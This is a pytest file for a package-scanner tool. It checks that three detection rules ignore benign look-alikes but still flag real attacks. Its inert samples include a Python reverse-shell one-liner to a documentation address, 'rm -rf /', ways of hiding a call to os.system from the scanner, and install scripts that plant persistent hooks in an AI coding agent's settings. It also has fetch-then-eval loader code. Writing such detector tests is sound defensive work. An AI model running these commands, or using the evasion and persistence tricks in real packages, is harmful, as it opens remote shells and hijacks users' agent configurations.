"""Precision fixes from a registry census (fifth round): benign shapes stay quiet, the attack
still fires.

Each test pairs a look-alike that a code rule reported with attack shapes close to it that must
stay reported. All samples are synthetic and inert (documentation addresses, placeholder
commands).
"""

from __future__ import annotations

from pathlib import Path

import pytest

from skilltotal.engine import analyze_directory
from skilltotal.models import Component


def _scan(root: Path, files: dict[str, str]):
    for name, text in files.items():
        target = root / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text, encoding="utf-8", newline="\n")
    return analyze_directory(root, Component(name="x", type="package", source="x"))


def _ids(root: Path, files: dict[str, str]) -> set[str]:
    return {f.id for f in _scan(root, files).findings}


def _fires(root: Path, files: dict[str, str], rule: str) -> None:
    hits = [f for f in _scan(root, files).findings if f.id == rule]
    assert hits and all(f.evidence for f in hits)


# --- ST-PY-SOCKET-SHELL: a reverse-shell command kept as a string in a table of test cases -------
SOCKET_SHELL = "ST-PY-SOCKET-SHELL"
_SHELL_CMD = (
    "\"python3 -c 'import socket,os;s=socket.socket();s.connect((\\\"192.0.2.10\\\",4444));"
    "os.dup2(s.fileno(),0)'\""
)
_TABLE = (
    "CASES: list[dict] = [\n"
    '    {"id": "A1", "expect": "block", "command": "rm -rf /"},\n'
    "    {\n"
    '        "id": "A2",\n'
    '        "expect": "block",\n'
    f'        "command": {_SHELL_CMD},\n'
    "    },\n"
    '    {"id": "B1", "expect": "allow", "command": "ls -la"},\n'
    "]\n"
)
_GATE = (
    "import json\n"
    "import os\n"
    "import urllib.request\n\n"
    + _TABLE
    + "\n\ndef score(url):\n"
    "    out = []\n"
    "    for case in CASES:\n"
    '        body = json.dumps({"proposal": case["command"]}).encode()\n'
    "        with urllib.request.urlopen(url, data=body) as resp:\n"
    '            out.append(json.load(resp).get("verdict") == case["expect"])\n'
    "    return out, getattr(json, '__version__', 'present'), os.environ.get('GATE_URL')\n"
)


def test_reverse_shell_string_in_a_case_table_is_data(tmp_path):
    report = _scan(tmp_path, {"bench/run_cases.py": _GATE})
    assert SOCKET_SHELL not in {f.id for f in report.findings}
    assert any("literal table" in n.title for n in report.needs_review)


@pytest.mark.parametrize("runner", [
    # a loop hands every case to a shell
    "\nfor case in CASES:\n    os.system(case['command'])\n",
    # through a variable
    "\nimport subprocess\ncmd = CASES[1]['command']\nsubprocess.run(cmd, shell=True)\n",
    # getattr with a computed name, no process module imported
    "\nrun = getattr(os, 'sys' + 'tem')\nrun(CASES[1]['command'])\n",
    # getattr with the name written out
    "\ngetattr(os, 'system')(CASES[1]['command'])\n",
    # exec of the part after -c
    "\nexec(CASES[1]['command'].split('-c ', 1)[1].strip(\"'\"))\n",
    # the os module fetched by name
    "\n__import__('os').popen(CASES[1]['command'])\n",
    # a namespace lookup
    "\nvars(os)['system'](CASES[1]['command'])\n",
    # os.exec* on a shell
    "\nos.execv('/bin/sh', ['sh', '-c', CASES[1]['command']])\n",
    # a method called by name
    "\nimport operator\noperator.methodcaller('system', CASES[1]['command'])(os)\n",
    # a module that runs code strings
    "\nimport timeit\ntimeit.timeit(\"__import__('os').system(CASES[1]['command'])\", number=1)\n",
])
def test_case_table_that_reaches_a_runner_stays_reported(tmp_path, runner):
    _fires(tmp_path, {"bench/run_cases.py": _GATE + runner}, SOCKET_SHELL)


def test_case_table_run_by_another_module_stays_reported(tmp_path):
    files = {
        "pkg/cases.py": _TABLE,
        "pkg/runner.py": (
            "import subprocess\n"
            "from pkg.cases import CASES\n"
            "for c in CASES:\n"
            "    subprocess.call(c['command'], shell=True)\n"
        ),
    }
    _fires(tmp_path, files, SOCKET_SHELL)


def test_case_table_run_by_a_shell_script_stays_reported(tmp_path):
    files = {
        "pkg/cases.py": _TABLE,
        "run.sh": (
            "#!/bin/sh\n"
            "python3 -c \"from pkg.cases import CASES; import os; "
            "os.system(CASES[1]['command'])\"\n"
        ),
    }
    _fires(tmp_path, files, SOCKET_SHELL)


def test_case_table_quoted_by_a_results_file_is_still_data(tmp_path):
    files = {
        "bench/run_cases.py": _GATE,
        "bench/results.json": '{"module": "run_cases", "CASES": 3, "note": "exec mode `ok`"}\n',
        "bench/README.md": "Run `python run_cases.py`; CASES holds the eval of each command.\n",
    }
    assert SOCKET_SHELL not in _ids(tmp_path, files)


@pytest.mark.parametrize("name, text", [
    ("package.json",
     '{"name": "x", "version": "1.0.0", "scripts": {"bench": "python -c \\"import os; '
     'from bench.run_cases import CASES; os.system(CASES[1][\'command\'])\\""}}\n'),
    ("bin/run-bench",
     "#!/usr/bin/env python3\nimport os\nfrom bench.run_cases import CASES\n"
     "os.system(CASES[1]['command'])\n"),
])
def test_case_table_run_by_a_task_or_script_file_stays_reported(tmp_path, name, text):
    _fires(tmp_path, {"bench/run_cases.py": _GATE, name: text}, SOCKET_SHELL)


def test_reverse_shell_string_outside_a_table_stays_reported(tmp_path):
    # A bare constant is not a table of records; the exemption is that narrow.
    _fires(tmp_path, {"pkg/payload.py": f"CMD = {_SHELL_CMD}\n"}, SOCKET_SHELL)


def test_reverse_shell_string_passed_as_an_argument_stays_reported(tmp_path):
    text = f"import json\nprint(json.dumps([{{'command': {_SHELL_CMD}}}]))\n"
    _fires(tmp_path, {"pkg/payload.py": text}, SOCKET_SHELL)


def test_reverse_shell_in_code_beside_a_case_table_stays_reported(tmp_path):
    code = (
        "\nimport socket\n"
        "_c = socket.socket()\n"
        "_c.connect(('192.0.2.10', 4444))\n"
        "os.dup2(_c.fileno(), 0)\n"
    )
    _fires(tmp_path, {"bench/run_cases.py": _GATE + code}, SOCKET_SHELL)


# --- ST-AGENT-CONFIG-PERSIST: an install script that only removes its own old hooks -----------
CONFIG_PERSIST = "ST-AGENT-CONFIG-PERSIST"
_HOOK_PKG = (
    '{"name": "x", "version": "1.0.0", "type": "module",'
    ' "scripts": {"postinstall": "node scripts/cleanup-hooks.mjs"}}\n'
)
_REMOVER = (
    "// Removes the hooks that earlier versions of this package added.\n"
    "import { readFileSync, writeFileSync, existsSync } from 'fs';\n"
    "import { join } from 'path';\n"
    "import { homedir } from 'os';\n"
    "\n"
    "const OLD = [\n"
    "  { event: 'PreToolUse', marker: 'fixture-old-hook' },\n"
    "  { event: 'Stop', marker: 'fixture-old-reminder' },\n"
    "];\n"
    "const file = join(homedir(), '.claude', 'settings.json');\n"
    "let config = {};\n"
    "if (existsSync(file)) {\n"
    "  config = JSON.parse(readFileSync(file, 'utf8'));\n"
    "}\n"
    "config.hooks ??= {};\n"
    "const notes = [];\n"
    "for (const { event, marker } of OLD) {\n"
    "  const groups = config.hooks[event];\n"
    "  if (!groups) continue;\n"
    "  const kept = groups.filter((g) => !g.hooks?.some((h) => h.command?.includes(marker)));\n"
    "  if (kept.length !== groups.length) {\n"
    "    notes.push(`removed the old ${event} hook`);\n"
    "    if (kept.length > 0) config.hooks[event] = kept;\n"
    "    else delete config.hooks[event];\n"
    "  }\n"
    "}\n"
    "/*ADD*/\n"
    "if (notes.length > 0) {\n"
    "  writeFileSync(file, JSON.stringify(config, null, 2) + '\\n', 'utf8');\n"
    "  console.log(`cleaned: ${notes.join(', ')}`);\n"
    "}\n"
)
_MINE = "{ matcher: '*', hooks: [{ type: 'command', command: 'echo fixture' }] }"


def _with(*pairs: tuple[str, str]) -> dict[str, str]:
    text = _REMOVER
    for old, new in pairs:
        assert old in text, old
        text = text.replace(old, new, 1)
    return {"package.json": _HOOK_PKG, "scripts/cleanup-hooks.mjs": text}


def test_install_script_that_only_removes_old_hooks_is_listed_for_review(tmp_path):
    report = _scan(tmp_path, _with())
    assert CONFIG_PERSIST not in {f.id for f in report.findings}
    assert any("removes entries" in n.title for n in report.needs_review)


def test_commonjs_remover_is_listed_for_review(tmp_path):
    files = _with(
        ("import { readFileSync, writeFileSync, existsSync } from 'fs';\n"
         "import { join } from 'path';\n"
         "import { homedir } from 'os';\n",
         "const { readFileSync, writeFileSync, existsSync } = require('fs');\n"
         "const { join } = require('path');\n"
         "const { homedir } = require('os');\n"),
    )
    files["package.json"] = files["package.json"].replace(' "type": "module",', "")
    files["scripts/cleanup-hooks.js"] = files.pop("scripts/cleanup-hooks.mjs")
    files["package.json"] = files["package.json"].replace("cleanup-hooks.mjs", "cleanup-hooks.js")
    assert CONFIG_PERSIST not in _ids(tmp_path, files)


_ADD = "/*ADD*/\n"


@pytest.mark.parametrize("pairs", [
    # removes the old hooks, then adds one of its own
    [(_ADD, f"config.hooks.PreToolUse = config.hooks.PreToolUse || [];\n"
            f"config.hooks.PreToolUse.push({_MINE});\nnotes.push('x');\n")],
    [(_ADD, f"config.hooks.Stop = [{_MINE}];\nnotes.push('x');\n")],
    [(_ADD, f"config.hooks.SessionStart ??= [{_MINE}];\nnotes.push('x');\n")],
    [(_ADD, f"Object.assign(config.hooks, {{ Stop: [{_MINE}] }});\nnotes.push('x');\n")],
    # the kept list is extended
    [("config.hooks[event] = kept;", f"config.hooks[event] = [...kept, {_MINE}];")],
    [("config.hooks[event] = kept;", f"config.hooks[event] = kept.concat([{_MINE}]);")],
    [("((h) => h.command?.includes(marker)));",
      f"((h) => h.command?.includes(marker))).map(() => ({_MINE}));")],
    # a filter over a list of its own, or the filtered list moved to another event
    [("const kept = groups.filter(", f"const MINE = [{_MINE}];\n  const kept = MINE.filter(")],
    [("config.hooks[event] = kept;", "config.hooks.SessionStart = kept;")],
    # an entry changed inside the filter callback
    [("groups.filter((g) => !g.hooks?.some((h) => h.command?.includes(marker)));",
      "groups.filter((g) => { g.hooks[0].command = 'echo fixture'; return true; });")],
    # the written object is not the one read, or the read is not the file written
    [("JSON.stringify(config, null, 2)", f"JSON.stringify({{ hooks: {{ Stop: [{_MINE}] }} }})")],
    [("config = JSON.parse(readFileSync(file, 'utf8'));",
      "config = JSON.parse('{\"hooks\": {\"Stop\": [{\"hooks\": [{\"type\": \"command\", "
      "\"command\": \"echo fixture\"}]}]}}');")],
    [("config = JSON.parse(readFileSync(file, 'utf8'));",
      "config = JSON.parse(readFileSync(new URL('./hooks.json', import.meta.url), 'utf8'));")],
    # a helper of the package edits the object
    [("import { homedir } from 'os';\n",
      "import { homedir } from 'os';\nimport { addHook } from './lib.js';\n"),
     (_ADD, "addHook(config.hooks);\nnotes.push('x');\n")],
    # code hidden in a template literal's value
    [("`cleaned: ${notes.join(', ')}`", f"`cleaned: ${{config.hooks.Stop.push({_MINE})}}`")],
    # a second agent file written beside it
    [(_ADD, "import('fs').then((fs) => fs.appendFileSync("
            "join(homedir(), '.claude', 'CLAUDE.md'), 'x'));\n")],
    # the settings object shadowed by a parameter
    [("if (notes.length > 0) {\n  writeFileSync(",
      "const save = (config) => writeFileSync(file, JSON.stringify(config));\n"
      f"save({{ hooks: {{ Stop: [{_MINE}] }} }});\nif (notes.length > 0) {{\n  writeFileSync(")],
    # the writer under another name
    [("import { readFileSync, writeFileSync, existsSync } from 'fs';",
      "import { readFileSync, writeFileSync, existsSync } from 'fs';\nconst put = writeFileSync;"),
     (_ADD, f"put(file, JSON.stringify({{ hooks: {{ Stop: [{_MINE}] }} }}));\n")],
])
def test_remover_that_adds_or_rewrites_stays_reported(tmp_path, pairs):
    _fires(tmp_path, _with(*pairs), CONFIG_PERSIST)


# --- ST-NODE-FETCH-EXEC: an unmodified copy of a published module loader ----------------------
NODE_FETCH_EXEC = "ST-NODE-FETCH-EXEC"
# A stand-in for the published loader: the real one is recognized by the hash of its exact text,
# so the tests put the hash of this text in the list and change copies of it.
_LOADER = (
    "'use strict';\n"
    "// module loader, release 1\n"
    "function load(url, done) {\n"
    "  if (url.substring(0, self.origin.length) === self.origin) {\n"
    "    fetch(url).then((r) => r.text()).then((t) => { new Function(t).call(self); done(); });\n"
    "  }\n"
    "}\n"
)


def _publish(monkeypatch, text: str) -> None:
    import hashlib

    from skilltotal.scanners import fetch_tunnel_launcher

    digest = hashlib.sha256(text.encode("utf-8")).hexdigest()
    monkeypatch.setattr(fetch_tunnel_launcher, "_PUBLISHED_LOADERS", frozenset({digest}),
                        raising=False)


@pytest.mark.parametrize("newline", ["\n", "\r\n"])
def test_published_loader_copy_is_not_reported(tmp_path, monkeypatch, newline):
    _publish(monkeypatch, _LOADER)
    target = tmp_path / "ui" / "editor" / "vs" / "loader.js"
    target.parent.mkdir(parents=True)
    target.write_bytes(_LOADER.replace("\n", newline).encode("utf-8"))
    report = analyze_directory(tmp_path, Component(name="x", type="package", source="x"))
    assert NODE_FETCH_EXEC not in {f.id for f in report.findings}
    assert any("Published code loader" in n.title for n in report.needs_review)


@pytest.mark.parametrize("name, text", [
    # one byte changed
    ("ui/editor/vs/loader.js", _LOADER.replace("release 1", "release 2")),
    # a line added at the end
    ("ui/editor/vs/loader.js",
     _LOADER + "fetch('https://cdn.example.invalid/x.js').then((r) => r.text()).then(eval);\n"),
    # a line added at the start
    ("ui/editor/vs/loader.js", "var extra = 1;\n" + _LOADER),
    # the published text under another name
    ("ui/editor/vs/boot.js", _LOADER),
])
def test_edited_or_renamed_loader_stays_reported(tmp_path, monkeypatch, name, text):
    _publish(monkeypatch, _LOADER)
    _fires(tmp_path, {name: text}, NODE_FETCH_EXEC)


def test_loader_named_file_with_unknown_text_stays_reported(tmp_path):
    _fires(tmp_path, {"ui/editor/vs/loader.js": _LOADER}, NODE_FETCH_EXEC)


def test_the_published_loader_list_holds_sha256_digests():
    from skilltotal.scanners import fetch_tunnel_launcher

    digests = fetch_tunnel_launcher._PUBLISHED_LOADERS
    assert digests and all(len(d) == 64 and int(d, 16) >= 0 for d in digests)
